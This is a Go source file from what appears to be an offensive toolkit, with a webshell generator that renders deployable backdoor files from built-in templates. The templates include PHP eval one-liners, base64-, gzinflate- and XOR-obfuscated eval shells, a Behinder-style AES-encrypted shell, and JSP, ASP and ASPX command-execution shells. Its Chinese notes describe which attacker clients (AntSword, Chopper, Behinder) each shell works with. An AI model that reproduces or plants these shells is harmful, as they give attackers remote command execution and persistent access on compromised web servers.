package webshell

import (
	"crypto/md5"
	"encoding/hex"
	"errors"
	"fmt"
	"regexp"
	"strings"
)

const (
	tmplPHPEval = `<?php @eval($_POST['{{password}}']);?>`

	tmplPHPBase64 = `<?php @eval(base64_decode($_POST['{{password}}']));?>`

	tmplPHPGzinflate = `<?php @eval(gzinflate(base64_decode($_POST['{{password}}'])));?>`

	tmplPHPXOR = `<?php
@error_reporting(0);
$k='{{key16}}';
$x=base64_decode($_POST['{{password}}']);
for($i=0;$i<strlen($x);$i++){$x[$i]=$x[$i]^$k[($i+1)&15];}
@eval($x);
?>`

	tmplPHPBehinder = `<?php
@error_reporting(0);
session_start();
$key="{{key16}}";
$_SESSION['k']=$key;
session_write_close();
$post=file_get_contents("php://input");
if(!extension_loaded('openssl')){
  $t="base64_"."decode";
  $post=$t($post."");
  for($i=0;$i<strlen($post);$i++){$post[$i]=$post[$i]^$key[$i+1&15];}
}else{
  $post=openssl_decrypt($post,"AES128",$key);
}
$arr=explode('|',$post);
$func=$arr[0];
$params=$arr[1];
class C{public function __invoke($p){eval($p);}}
@call_user_func(new C(),$params);
?>`

	tmplJSPCmd = `<%@ page import="java.util.*,java.io.*" pageEncoding="UTF-8"%><%
String cmd=request.getParameter("{{password}}");
if(cmd!=null){
  String[] argv = System.getProperty("os.name").toLowerCase().contains("win") ? new String[]{"cmd.exe","/c",cmd} : new String[]{"/bin/sh","-c",cmd};
  Process p=Runtime.getRuntime().exec(argv);
  java.io.InputStream in=p.getInputStream();
  int a; byte[] b=new byte[4096];
  out.print("<pre>");
  while((a=in.read(b))!=-1){ out.print(new String(b,0,a)); }
  out.print("</pre>");
}
%>`

	tmplASPCmd = `<%
Set o=CreateObject("WScript.Shell")
Set e=o.Exec(request("{{password}}"))
Response.Write e.StdOut.ReadAll()
%>`

	tmplASPXCmd = `<%@ Page Language="Jscript" validateRequest="false"%><%eval(Request.Item["{{password}}"],"unsafe");%>`
)

var presetBodies = map[string]string{
	"php-eval":      tmplPHPEval,
	"antsword-php":  tmplPHPEval,
	"php-base64":    tmplPHPBase64,
	"php-gzinflate": tmplPHPGzinflate,
	"php-xor":       tmplPHPXOR,
	"php-behinder":  tmplPHPBehinder,
	"jsp-cmd":       tmplJSPCmd,
	"asp-cmd":       tmplASPCmd,
	"aspx-cmd":      tmplASPXCmd,
}

var presetList = []Preset{
	{
		Key: "php-eval", Name: "PHP eval 一句话（菜刀/蚁剑 eval 型通用）", Language: LangPHP, Tool: "chopper",
		Variant: "eval", Protocol: ProtoRaw, Param: "pass", Ext: "php",
		Description: "表单参数直接 eval 的 PHP 一句话。菜刀/蚁剑（AntSword）把 PHP 代码放进同名参数即可；ARNOEX 用 raw 直连。",
	},
	{
		Key: "antsword-php", Name: "PHP eval 一句话（AntSword 参数 ant）", Language: LangPHP, Tool: "antsword",
		Variant: "eval", Protocol: ProtoRaw, Param: "ant", Ext: "php",
		Description: "参数名 ant 的 PHP eval 一句话；AntSword PHP 默认（含 base64 等自解码包装）可直接连接，ARNOEX 用 raw 直连。",
	},
	{
		Key: "php-base64", Name: "PHP base64 eval 一句话（ARNOEX base64 协议）", Language: LangPHP, Tool: "custom",
		Variant: "base64", Protocol: ProtoBase64, Param: "pass", Ext: "php",
		Description: "表单参数 base64 解码后 eval；ARNOEX 用 base64 协议。外部客户端需配置同参数名的 base64 eval 模式（不是 AntSword 默认包装）。",
	},
	{
		Key: "php-gzinflate", Name: "PHP gzinflate+base64 eval 一句话（ARNOEX gzinflate 协议）", Language: LangPHP, Tool: "custom",
		Variant: "gzinflate", Protocol: ProtoGzinflate, Param: "pass", Ext: "php",
		Description: "表单参数 base64 解码后 gzinflate（raw deflate）解压再 eval；ARNOEX 用 gzinflate 协议。",
	},
	{
		Key: "php-xor", Name: "PHP 自定义 XOR+base64 eval（非原版哥斯拉）", Language: LangPHP, Tool: "custom",
		Variant: "xor", Protocol: ProtoXOR, Param: "pass", Ext: "php", NeedsKey: true,
		Description: "ARNOEX 自带的简化 XOR+base64 eval 壳：参数 base64 解码后按 16 字节密钥偏移 (i+1)&15 异或再 eval；仅配套 ARNOEX xor 协议，不与原版 Godzilla 的会话 payload/run 协议互通。",
	},
	{
		Key: "php-behinder", Name: "PHP 冰蝎 Behinder v3 风格（AES-128-CBC）", Language: LangPHP, Tool: "behinder",
		Variant: "aes", Protocol: ProtoBehinder, Param: "", Ext: "php", NeedsKey: true,
		Description: "与 Behinder v3 PHP 标准壳一致的 AES-128-CBC（零 IV、PKCS#7、base64 请求体、assert| 前缀）。密钥=md5(连接密码) 前16位；生成时必须显式提供密钥，不内置默认密钥。ARNOEX behinder 协议与官方 Behinder v3 PHP 壳实测互通。",
	},
	{
		Key: "jsp-cmd", Name: "JSP 直连命令壳（ARNOEX cmd 协议）", Language: LangJSP, Tool: "custom",
		Variant: "cmd", Protocol: ProtoCmd, Param: "pass", Ext: "jsp",
		Description: "表单参数传系统命令，Runtime.exec 执行并回显 stdout（<pre> 包裹）；ARNOEX 用 cmd 直连。不是 AntSword/菜刀默认 JSP（其向 JSP 壳提交 Java 类字节，需专用 AntSword JSP 壳）。",
	},
	{
		Key: "asp-cmd", Name: "ASP 直连命令壳（ARNOEX cmd 协议）", Language: LangASP, Tool: "custom",
		Variant: "cmd", Protocol: ProtoCmd, Param: "pass", Ext: "asp",
		Description: "WScript.Shell 执行表单参数中的命令并回显 stdout；ARNOEX 用 cmd 直连。不是 eval(request(...)) 型 ASP 一句话，不能直接套 AntSword/菜刀默认 ASP 编码。",
	},
	{
		Key: "aspx-cmd", Name: "ASPX JScript eval 一句话（ARNOEX raw 协议）", Language: LangASPX, Tool: "custom",
		Variant: "eval", Protocol: ProtoRaw, Param: "pass", Ext: "aspx",
		Description: "JScript eval 一句话；ARNOEX raw 发送 WScript.Shell JScript 代码。仅与支持 JScript eval 的外部客户端兼容；不与 AntSword ASPX 默认（.NET Assembly 类加载）协议互通。",
	},
}

var (
	passwordRE = regexp.MustCompile(`^[A-Za-z0-9_.@-]{1,64}$`)
	keyRE      = regexp.MustCompile(`^[A-Za-z0-9_.@-]{1,64}$`)
	filenameRE = regexp.MustCompile(`^[A-Za-z0-9._-]+$`)
)

// Presets returns a copy of the built-in preset catalog in stable order.
func Presets() []Preset {
	out := make([]Preset, len(presetList))
	copy(out, presetList)
	return out
}

// FindPreset finds a built-in preset by key.
func FindPreset(key string) (Preset, bool) {
	key = strings.TrimSpace(key)
	for _, p := range presetList {
		if p.Key == key {
			return p, true
		}
	}
	return Preset{}, false
}

// Key16 normalises a non-empty key to exactly 16 bytes. Empty keys remain empty;
// callers must supply a key explicitly. Keys shorter than 16 bytes repeat;
// longer keys are truncated.
func Key16(key string) string {
	if key == "" {
		return ""
	}
	if len(key) >= 16 {
		return key[:16]
	}
	var b strings.Builder
	for b.Len() < 16 {
		b.WriteString(key)
	}
	return b.String()[:16]
}

// KeyFromPassword derives the 16-hex-character key used by Behinder / Godzilla
// style shells: the first 16 hex chars of md5(password). The caller supplies
// the password explicitly; no default connection password or key is embedded.
func KeyFromPassword(password string) string {
	sum := md5.Sum([]byte(password))
	return hex.EncodeToString(sum[:])[:16]
}

// DefaultExecTemplate returns the command-to-code template for a language.
// It is used when RequestSpec.ExecTemplate is empty.
func DefaultExecTemplate(lang string) string {
	switch strings.ToLower(strings.TrimSpace(lang)) {
	case LangASP:
		return `Set o=CreateObject("WScript.Shell"):Set e=o.Exec("{{cmd_asp}}"):Response.Write e.StdOut.ReadAll()`
	case LangASPX:
		return `var c=new ActiveXObject("WScript.Shell");var e=c.Exec("{{js}}");Response.Write(e.StdOut.ReadAll());`
	case LangJSP:
		return `Runtime.getRuntime().exec("{{js}}")`
	default:
		return `@system(base64_decode('{{b64}}'));`
	}
}

// Generate renders one shell file from a preset or a custom template.
func Generate(req GenerateRequest) (*Generated, error) {
	var (
		preset    Preset
		hasPreset bool
	)
	if key := strings.TrimSpace(req.Preset); key != "" {
		p, ok := FindPreset(key)
		if !ok {
			return nil, fmt.Errorf("webshell: unknown preset %q", key)
		}
		preset, hasPreset = p, true
	}

	if k := strings.TrimSpace(req.Key); k != "" && !keyRE.MatchString(k) {
		return nil, errors.New("webshell: key must be 1-64 chars of A-Z a-z 0-9 _ . @ -")
	}
	key := Key16(strings.TrimSpace(req.Key))

	password := strings.TrimSpace(req.Password)
	if password == "" {
		return nil, errors.New("webshell: password/parameter is required; no default credential is embedded")
	}
	if !passwordRE.MatchString(password) {
		return nil, errors.New("webshell: password/parameter must be 1-64 chars of A-Z a-z 0-9 _ . @ -")
	}

	lang := strings.ToLower(strings.TrimSpace(req.Language))
	tool := strings.TrimSpace(req.Tool)
	protocol := strings.ToLower(strings.TrimSpace(req.Protocol))
	param := strings.TrimSpace(req.Param)
	template := req.Template
	presetKey := "custom"

	if hasPreset {
		presetKey = preset.Key
		if lang == "" {
			lang = preset.Language
		}
		if tool == "" {
			tool = preset.Tool
		}
		if protocol == "" {
			protocol = preset.Protocol
		}
		if param == "" && strings.TrimSpace(req.Password) == "" {
			param = preset.Param
		}
		if template == "" {
			template = presetBodies[preset.Key]
		}
	}
	if strings.TrimSpace(template) == "" {
		return nil, errors.New("webshell: either a built-in preset or a template body is required")
	}
	if lang == "" {
		lang = LangPHP
	}
	if !isSupportedLang(lang) {
		return nil, fmt.Errorf("webshell: unsupported language %q", lang)
	}
	if tool == "" {
		tool = "custom"
	}
	if protocol == "" {
		protocol = ProtoRaw
	}
	if !isSupportedProtocol(protocol) {
		return nil, fmt.Errorf("webshell: unsupported protocol %q", protocol)
	}
	if param == "" && protocol != ProtoBehinder {
		param = password
	}
	if protocol == ProtoBehinder {
		param = ""
	}
	needsKey := (hasPreset && preset.NeedsKey) || protocol == ProtoBehinder || protocol == ProtoXOR ||
		strings.Contains(template, "{{key}}") || strings.Contains(template, "{{key16}}")
	if needsKey && key == "" {
		return nil, errors.New("webshell: key is required for xor/behinder presets; provide an explicit key (e.g. first 16 hex chars of md5(connection password))")
	}

	content := strings.NewReplacer(
		"{{password}}", password,
		"{{key16}}", key,
		"{{key}}", key,
	).Replace(template)

	ext := extForLang(lang)
	filename := strings.TrimSpace(req.Filename)
	if filename == "" {
		if presetKey == "custom" {
			filename = "shell." + ext
		} else {
			filename = presetKey + "." + ext
		}
	} else if !strings.Contains(strings.TrimSpace(filename), ".") {
		filename = strings.TrimSpace(filename) + "." + ext
	}
	name, err := sanitizeFilename(filename)
	if err != nil {
		return nil, err
	}

	notes := fmt.Sprintf("协议=%s", protocol)
	if param != "" {
		notes += "，参数=" + param
	}
	if hasPreset && preset.NeedsKey {
		notes += "，密钥=" + key
	}
	if protocol == ProtoRaw || protocol == ProtoBase64 || protocol == ProtoGzinflate || protocol == ProtoXOR {
		notes += "；连接端请使用相同协议与参数名。"
	} else if protocol == ProtoBehinder {
		notes += "；连接端请使用 behinder 协议与相同密钥；Behinder 密钥=md5(连接密码) 前16位，必须显式设置且无内置默认值。"
	} else if protocol == ProtoCmd {
		notes += "；连接端直接提交命令。"
	}

	return &Generated{
		Filename: name,
		Language: lang,
		Tool:     tool,
		Preset:   presetKey,
		Protocol: protocol,
		Param:    param,
		Content:  []byte(content),
		Notes:    notes,
	}, nil
}

func isSupportedLang(lang string) bool {
	switch lang {
	case LangPHP, LangJSP, LangASP, LangASPX:
		return true
	}
	return false
}

func isSupportedProtocol(proto string) bool {
	switch proto {
	case ProtoRaw, ProtoBase64, ProtoGzinflate, ProtoXOR, ProtoBehinder, ProtoCmd:
		return true
	}
	return false
}

func extForLang(lang string) string {
	switch lang {
	case LangJSP:
		return "jsp"
	case LangASP:
		return "asp"
	case LangASPX:
		return "aspx"
	default:
		return "php"
	}
}

func sanitizeFilename(name string) (string, error) {
	name = strings.TrimSpace(name)
	if name == "" || name == "." || name == ".." || strings.HasSuffix(name, ".") {
		return "", errors.New("webshell: invalid filename")
	}
	if strings.ContainsAny(name, `/\`) || len(name) > 128 || !filenameRE.MatchString(name) {
		return "", errors.New("webshell: filename may only contain A-Z a-z 0-9 . _ - (no path separators, max 128 chars)")
	}
	return name, nil
}
